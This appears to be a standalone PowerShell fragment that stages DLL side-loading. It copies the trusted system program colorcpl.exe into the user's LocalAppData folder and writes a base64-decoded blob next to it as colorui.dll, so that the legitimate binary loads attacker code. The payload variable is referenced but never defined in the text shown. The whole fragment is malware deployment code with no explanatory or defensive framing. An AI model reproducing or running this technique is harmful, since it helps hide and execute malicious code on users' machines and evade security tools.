$sys = [Environment]::GetFolderPath('System')
$dst = [Environment]::GetFolderPath('LocalApplicationData')
$hostExe = Join-Path $sys 'colorcpl.exe'
$target = Join-Path $dst 'colorcpl.exe'
Copy-Item $hostExe $target
$dll = Join-Path $dst 'colorui.dll'
[IO.File]::WriteAllBytes($dll, [Convert]::FromBase64String($encoded))
